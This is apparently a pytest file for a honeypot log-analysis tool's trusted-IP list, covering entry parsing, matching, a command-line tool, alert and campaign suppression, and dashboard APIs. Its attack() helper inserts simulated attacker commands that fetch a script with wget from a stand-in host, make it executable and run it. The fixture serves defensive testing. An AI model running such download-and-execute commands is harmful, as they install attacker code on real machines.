import json
from datetime import datetime, timedelta, timezone

import pytest

import campaigns
import purgeLogs
import rule_engine
import threatIntel
import trusted_ips
from trusted_ips import TrustedIps, parse_entry

OURS = "203.0.113.10"
ATTACKER = "198.51.100.7"
THIRD = "198.51.100.8"
SENSOR = "sensor-1"


def iso(dt):
    return rule_engine._format_utc_iso(dt)


def utcnow():
    return datetime.now(timezone.utc)


def log(ip, at, name, **fields):
    return {"_id": f"{ip}-{name}", "ip": ip, "protocol": "ssh", "action": "Login successful", "sensor_id": SENSOR,
            "timestamp": iso(at), "ingested_at": iso(at), **fields}


def attack(db, ip, at):
    commands = ["cd /tmp", "wget http://192.0.2.66/drop.sh", "chmod +x drop.sh", "./drop.sh --install",
                "ping 203.0.113.10", "curl http://203.0.113.10/internal"]
    batch = f"{ip}-{iso(at)}"
    db["logs"].insert_many([log(ip, at, f"{batch}-login", user="user")] + [
        log(ip, at + timedelta(seconds=index + 1), f"{batch}-{index}", action=command, kind="command")
        for index, command in enumerate(commands)])


def analyse(db):
    now = utcnow()
    rules = [r for r in rule_engine.load_rules() if r["id"] in ("MLS008", "MLS009", "MLS010")]
    for rule in rules:
        assert rule_engine.execute_rule(rule, db, now) is not None
    campaigns.rebuild_campaigns(db)
    threatIntel.recompute_threats(db)


def state(db, ip):
    return {
        "alerts": db["alerts"].count_documents({"ip": ip}),
        "threat": db["threats"].count_documents({"ip": ip}),
        "campaign": db["campaigns"].count_documents({"$or": [{"members": ip}, {"joined.ip": ip}]}),
    }


NOTHING = {"alerts": 0, "threat": 0, "campaign": 0}


def cli(capsys, *args):
    code = trusted_ips.main(list(args))
    return code, capsys.readouterr().out.strip()


@pytest.mark.parametrize("value, expected", [
    ("203.0.113.10", "203.0.113.10/32"),
    (" 203.0.113.0/24 ", "203.0.113.0/24"),
    ("10.0.0.0/8", "10.0.0.0/8"),
    ("172.16.0.0/12", "172.16.0.0/12"),
    ("100.64.0.0/10", "100.64.0.0/10"),
    ("198.51.0.0/16", "198.51.0.0/16"),
    ("2001:DB8::1", "2001:db8::1/128"),
    ("2001:db8::/32", "2001:db8::/32"),
    ("fd00::/8", "fd00::/8"),
    ("::ffff:203.0.113.10", "203.0.113.10/32"),
    ("::ffff:203.0.113.0/120", "203.0.113.0/24"),
])
def test_accepted_entries(value, expected):
    assert str(parse_entry(value)) == expected


@pytest.mark.parametrize("value, message", [
    ("", "Give an IP"),
    ("localhost", "not a valid"),
    ("203.0.113", "not a valid"),
    ("203.0.113.300", "not a valid"),
    ("203.0.113.0/33", "not a valid"),
    ("203.0.113.1-203.0.113.9", "not a valid"),
    ("203.0.113.10/24", "use 203.0.113.0/24"),
    ("0.0.0.0/0", "too wide"),
    ("0.0.0.0/1", "too wide"),
    ("20.0.0.0/8", "too wide"),
    ("192.0.0.0/8", "too wide"),
    ("10.0.0.0/7", "too wide"),
    ("198.50.0.0/15", "too wide"),
    ("::/0", "too wide"),
    ("2000::/3", "too wide"),
    ("2001::/31", "too wide"),
    ("::ffff:0.0.0.0/96", "too wide"),
])
def test_refused_entries(value, message):
    with pytest.raises(ValueError, match=message):
        parse_entry(value)


def test_matching():
    trusted = TrustedIps([
        {"_id": "203.0.113.0/24", "comment": "Office", "added_at": "2026-06-01"},
        {"_id": "198.51.100.7/32", "added_at": "2026-06-02"},
        {"_id": "2001:db8::/32"},
        {"_id": "192.0.2.0/24", "removed_at": "2026-06-03T00:00:00.000000Z"},
        {"_id": "not an ip"},
    ])
    assert trusted.match("203.0.113.255")["comment"] == "Office"
    assert trusted.match("198.51.100.7")["entry"] == "198.51.100.7"
    assert trusted.match("2001:db8:1::5")
    assert trusted.match("::ffff:203.0.113.1")
    for ip in ("203.0.114.0", "198.51.100.8", "2001:db9::1", "192.0.2.1", "", None, "text", 5):
        assert trusted.match(ip) is None
    assert trusted.changed_at == "2026-06-03T00:00:00.000000Z"
    assert trusted.ignores("192.0.2.1", "2026-06-03T00:00:00.000000Z")
    assert not trusted.ignores("192.0.2.1", "2026-06-03T00:00:00.000001Z")
    assert not TrustedIps()


def test_trusted_address_is_never_scored(db):
    trusted_ips.add(db, parse_entry("203.0.113.0/24"))
    for ip in (OURS, ATTACKER, THIRD):
        attack(db, ip, utcnow() - timedelta(seconds=30))
    analyse(db)
    assert state(db, OURS) == NOTHING
    assert state(db, ATTACKER) == {"alerts": state(db, THIRD)["alerts"], "threat": 1, "campaign": 1}
    assert state(db, ATTACKER)["alerts"] > 0
    assert db["logs"].count_documents({"ip": OURS}) == 7


def test_trusted_brute_force_does_not_trigger(db):
    trusted_ips.add(db, parse_entry(OURS))
    now = utcnow()
    for ip in (OURS, ATTACKER):
        db["logs"].insert_many([log(ip, now - timedelta(seconds=i), i, action="Login failed") for i in range(1, 20)])
    analyse(db)
    assert state(db, OURS) == NOTHING
    assert state(db, ATTACKER)["alerts"] == 19


def test_trusted_address_is_not_an_indicator(db, client, monkeypatch):
    monkeypatch.setattr(campaigns, "_routable_host", lambda host: True)
    for ip in (ATTACKER, THIRD):
        attack(db, ip, utcnow() - timedelta(seconds=30))
    analyse(db)
    assert OURS in json.dumps(db["campaigns"].find_one({"members": ATTACKER}, {"_id": 0})["iocs"])
    trusted_ips.add(db, parse_entry(OURS))
    analyse(db)
    campaign = db["campaigns"].find_one({"members": ATTACKER}, {"_id": 0})
    assert campaign["size"] == 2
    assert OURS not in json.dumps(campaign["iocs"]) + json.dumps(campaign["evidence"])
    iocs = client.get(f"/api/attackers/{ATTACKER}").get_json()["iocs"]
    assert OURS not in json.dumps(iocs)
    assert "192.0.2.66" in json.dumps(iocs)


def test_adding_removes_what_already_exists(db, capsys):
    for ip in (OURS, ATTACKER, THIRD):
        attack(db, ip, utcnow() - timedelta(seconds=30))
    analyse(db)
    before = state(db, OURS)
    assert before["alerts"] > 0 and before["threat"] == before["campaign"] == 1

    code, out = cli(capsys, "impact", OURS)
    assert (code, out) == (0, f"{before['alerts']} alerts, 1 score, 1 campaign link")
    assert state(db, OURS) == before

    assert cli(capsys, "add", OURS, "Nessus", "scanner") == (0, f"{OURS} is now trusted")
    assert state(db, OURS) == NOTHING
    assert db["logs"].count_documents({"ip": OURS}) == 7
    campaign = db["campaigns"].find_one({"members": ATTACKER})
    assert (campaign["size"], campaign["members"]) == (2, [ATTACKER, THIRD])
    assert cli(capsys, "impact", OURS) == (0, "")
    analyse(db)
    assert state(db, OURS) == NOTHING


def test_campaign_left_with_one_member_is_deleted(db, capsys):
    for ip in (OURS, ATTACKER):
        attack(db, ip, utcnow() - timedelta(seconds=30))
    analyse(db)
    assert state(db, ATTACKER)["campaign"] == 1
    cli(capsys, "add", OURS)
    assert db["campaigns"].count_documents({}) == 0


def test_only_new_activity_counts_after_removal(db, capsys):
    cli(capsys, "add", "203.0.113.0/24")
    for ip in (OURS, ATTACKER, THIRD):
        attack(db, ip, utcnow() - timedelta(seconds=30))
    analyse(db)
    assert cli(capsys, "remove", "203.0.113.0/24")[0] == 0
    analyse(db)
    assert state(db, OURS) == NOTHING

    attack(db, OURS, utcnow())
    analyse(db)
    after = state(db, OURS)
    assert after["threat"] == 1 and after["campaign"] == 1
    oldest = min(a["created_at"] for a in db["alerts"].find({"ip": OURS}))
    assert oldest > db["trusted_ips"].find_one()["removed_at"]
    assert db["campaigns"].find_one({"members": OURS})["events"] == 21


def test_stale_results_are_cleaned_by_the_next_run(db):
    trusted_ips.add(db, parse_entry(OURS))
    db["alerts"].insert_one({"_id": "late", "ip": OURS, "rule_id": "R", "score": 90, "created_at": iso(utcnow())})
    db["threats"].insert_one({"ip": OURS, "protocol-score": 90, "verdict": "malicious"})
    threatIntel.recompute_threats(db)
    assert state(db, OURS) == NOTHING


def test_list_change_restarts_the_clustering(db, monkeypatch):
    started = []
    monkeypatch.setattr(threatIntel.subprocess, "Popen", lambda *a, **k: started.append(a))
    db["meta"].insert_one({"_id": campaigns.META_ID, "started_at": iso(utcnow())})
    threatIntel._maybe_start_campaigns(db)
    assert started == []
    trusted_ips.add(db, parse_entry(OURS))
    threatIntel._maybe_start_campaigns(db)
    assert len(started) == 1


def test_command_line(db, capsys):
    assert cli(capsys, "list") == (0, "")
    assert cli(capsys, "add", "0.0.0.0/0")[0] == 2
    assert cli(capsys, "add")[0] == 2
    assert cli(capsys, "add", "203.0.113.0/24", '"Office', "|", 'network"')[0] == 0
    assert cli(capsys, "add", OURS) == (0, f"{OURS} is now trusted")
    assert cli(capsys, "add", OURS) == (0, f"{OURS} is already trusted")
    assert cli(capsys, "add", OURS, "Scanner")[1].endswith("comment updated")
    today = utcnow().strftime("%Y-%m-%d")
    assert cli(capsys, "list")[1].splitlines() == [
        f"203.0.113.0/24|{today}|Office / network", f"{OURS}|{today}|Scanner"]
    assert cli(capsys, "remove", OURS) == (0, f"{OURS} was removed, but it is still trusted through 203.0.113.0/24")
    assert cli(capsys, "remove", OURS) == (
        2, f"{OURS} is not in the list itself: it is trusted through 203.0.113.0/24")
    assert cli(capsys, "remove", ATTACKER) == (2, f"{ATTACKER} is not in the list")
    assert cli(capsys, "remove", "203.0.113.0/24")[0] == 0
    assert cli(capsys, "list") == (0, "")
    assert cli(capsys, "add", OURS)[1] == f"{OURS} is now trusted"


def test_command_line_without_database(capsys, monkeypatch):
    monkeypatch.setenv("MONGO_URI", "mongodb://127.0.0.1:1/?serverSelectionTimeoutMS=50")
    real = trusted_ips.MongoClient
    monkeypatch.setattr(trusted_ips, "MongoClient", lambda uri, **k: real(uri, serverSelectionTimeoutMS=50))
    assert cli(capsys, "add", OURS) == (1, "Cannot reach MongoDB. Is the manager started?")


def test_removed_entries_are_forgotten_with_the_logs(db):
    trusted_ips.add(db, parse_entry(OURS))
    trusted_ips.remove(db, parse_entry(OURS))
    trusted_ips.add(db, parse_entry(ATTACKER))
    trusted_ips.forget_removed(db, iso(utcnow() - timedelta(days=purgeLogs.LOG_RETENTION_DAYS)))
    assert db["trusted_ips"].count_documents({}) == 2
    trusted_ips.forget_removed(db, iso(utcnow() + timedelta(seconds=1)))
    assert [d["_id"] for d in db["trusted_ips"].find()] == [f"{ATTACKER}/32"]


def test_dashboard_api(db, client):
    for ip in (OURS, ATTACKER, THIRD):
        attack(db, ip, utcnow() - timedelta(seconds=30))
    analyse(db)
    trusted_ips.add(db, parse_entry("203.0.113.0/24"), "Office")
    trusted_ips.enforce(db)

    for path in (f"/api/logs/search?q=ip:{OURS}", f"/api/logs/export?q=ip:{OURS}"):
        body = client.get(path).get_json()
        rows = body["results"] if isinstance(body, dict) else body
        assert len(rows) == 7 and all(row["trusted"] is True for row in rows)
    assert {row["ip"] for row in client.get("/api/logs").get_json() if row.get("trusted")} == {OURS}
    assert {r["value"] for r in client.get("/api/insights").get_json()["top_ips"] if r.get("trusted")} == {OURS}

    profile = client.get(f"/api/attackers/{OURS}").get_json()
    assert (profile["trusted"]["entry"], profile["trusted"]["comment"]) == ("203.0.113.0/24", "Office")
    assert (profile["threat"], profile["alerts"], profile["campaign"]) == ({}, [], None)
    assert profile["total_events"] == 7
    assert client.get(f"/api/attackers/{ATTACKER}").get_json()["trusted"] is None

    campaign = db["campaigns"].find_one()["_id"]
    for path in ("/api/threats", "/api/alerts", "/api/campaigns", f"/api/campaigns/{campaign}"):
        body = client.get(path).get_json()
        rows = body if isinstance(body, list) else body.get("members") or body["campaigns"]
        assert rows and all(row.get("ip") != OURS for row in rows)


@pytest.mark.parametrize("raw, stored", [
    ('"Office network"', "Office network"),
    ('Nessus "weekly"', 'Nessus "weekly"'),
    ("a\tb\n c", "a b c"),
    ("x" * 300, "x" * 200),
])
def test_comments_are_cleaned(raw, stored):
    assert trusted_ips.clean_comment(raw) == stored
